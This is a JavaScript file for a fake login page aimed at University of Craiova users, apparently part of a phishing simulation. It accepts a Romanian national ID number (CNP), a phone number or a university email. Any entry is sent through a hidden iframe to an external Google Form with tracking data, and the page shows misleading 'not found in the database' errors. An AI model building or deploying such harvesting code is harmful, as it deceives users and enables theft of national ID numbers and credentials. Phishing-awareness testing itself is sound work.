var FORM_ID = "1FAIpQLSdWXlhdmEPK7-LM19T3I-6A0VuazQAnpHmlHspRdSqmMr0FXA";

var entryEvent = "entry.2087877708";     // event type
var entryUser = "entry.564419686";       // user
var entryTimestamp = "entry.1170617767"; // time + reaction

// ===== TOKEN UNIC (browser) =====
function getToken() {
    let t = localStorage.getItem("session_token");
    if (!t) {
        t = crypto.randomUUID();
        localStorage.setItem("session_token", t);
    }
    return t;
}

var token = getToken();

// ===== TIMP DESCHIDERE PAGINĂ =====
var pageOpenTime = Date.now();

// ===== SEND TO GOOGLE FORMS =====
function send(eventType, user, reaction) {

    var ts = new Date().toISOString().replace("T", " ").substring(0, 19);

    var iframe = document.createElement("iframe");
    iframe.style.display = "none";
    iframe.name = "fr" + Date.now();
    document.body.appendChild(iframe);

    var f = document.createElement("form");
    f.method = "POST";
    f.action = "https://docs.google.com/forms/d/e/" + FORM_ID + "/formResponse";
    f.target = iframe.name;

    function add(name, value) {
        var i = document.createElement("input");
        i.type = "hidden";
        i.name = name;
        i.value = value;
        f.appendChild(i);
    }

    add(entryEvent, eventType);
    add(entryUser, user || "");
    add(entryTimestamp, ts + (reaction ? " | reaction: " + reaction + "s" : ""));

    document.body.appendChild(f);
    f.submit();
}

$(document).ready(function () {

    // =========================
    // 1. PAGE OPENED (ONCE / TOKEN)
    // =========================
    if (!localStorage.getItem("opened_" + token)) {
        send("page_opened", token, "");
        localStorage.setItem("opened_" + token, "1");
    }

    $("#frmVerCnp").on("submit", function (event) {
        event.preventDefault();

        var inputVal = $("#inputCNP").val().trim().toLowerCase();

        var errorContainer = $("#frmErrorMsg");
        var errorText = $("#frmErrorMsg span");

        errorContainer.hide();

        // =========================
        // VALIDĂRI (PĂSTRATE EXACT)
        // =========================
        var cnpPattern = /^\d{13}$/;
        var phonePattern = /^(07\d{8}|02\d{8}|03\d{8}|\+407\d{8})$/;

        var isStudent = /^[a-z\-]+\.[a-z\-]+\.[a-z0-9]{3}@student\.ucv\.ro$/.test(inputVal);
        var isProfessor = /^[a-z\.\-]+@(edu\.ucv\.ro|inf\.ucv\.ro|ucv\.ro|adm\.ucv\.ro)$/.test(inputVal);

        // =========================
        // 2. USER ENTERED (DOAR VALID)
        // =========================
        if (inputVal.length > 3) {
            send("user_entered", inputVal, "");
        }

        // =========================
        // REACTION TIME
        // =========================
        var reactionTime = ((Date.now() - pageOpenTime) / 1000).toFixed(2);

        // =========================
        // 3. LOGIN SUCCESS (ONCE / TOKEN)
        // =========================
        function success(type) {

            if (localStorage.getItem("success_" + token)) return;
            localStorage.setItem("success_" + token, "1");

            send(
                "login_success_" + type,
                inputVal,
                reactionTime
            );
        }

        // =========================
        // VALIDARE FINALĂ (TALELE)
        // =========================
        if (cnpPattern.test(inputVal)) {
            success("cnp");
            window.location.href = "simulare.html?tip_cont=cnp";
            return;
        }

        if (phonePattern.test(inputVal)) {
            success("phone");
            window.location.href = "simulare.html?tip_cont=telefon";
            return;
        }

        if (isStudent) {
            success("student");
            window.location.href = "simulare.html?tip_cont=student";
            return;
        }

        if (isProfessor) {
            success("professor");
            window.location.href = "simulare.html?tip_cont=cadru_didactic";
            return;
        }

        // =========================
        // ERRORS (NU TRIMITE LOGIN)
        // =========================
         if (inputVal.length <= 3) {
            errorText.html(
                "Codul introdus a returnat date conflictuale!<br>" +
                "Folosiți altă modalitate de conectare!<br>" +
                "În cazul în care considerați necesar anunțați administratorii aplicației!"
            );
        } else {
            errorText.html(
                "Codul introdus de dumneavoastră nu se regăsește în baza de date!<br>" +
                "<ul style='margin-top:8px; margin-left:0; padding-left:45px; text-align:left; line-height:1.5;'>" +
                "<li>Încercați altă metodă de conectare (pentru informații suplimentare, consultați help-ul de mai jos)!</li>" +
                "<li>Dacă doriți înregistrarea unui cont nou, accesați link-ul Inregistreaza un cont nou (preînscriere)!</li>" +
                "</ul>"
            );
        }

        errorContainer.show();
    });
});
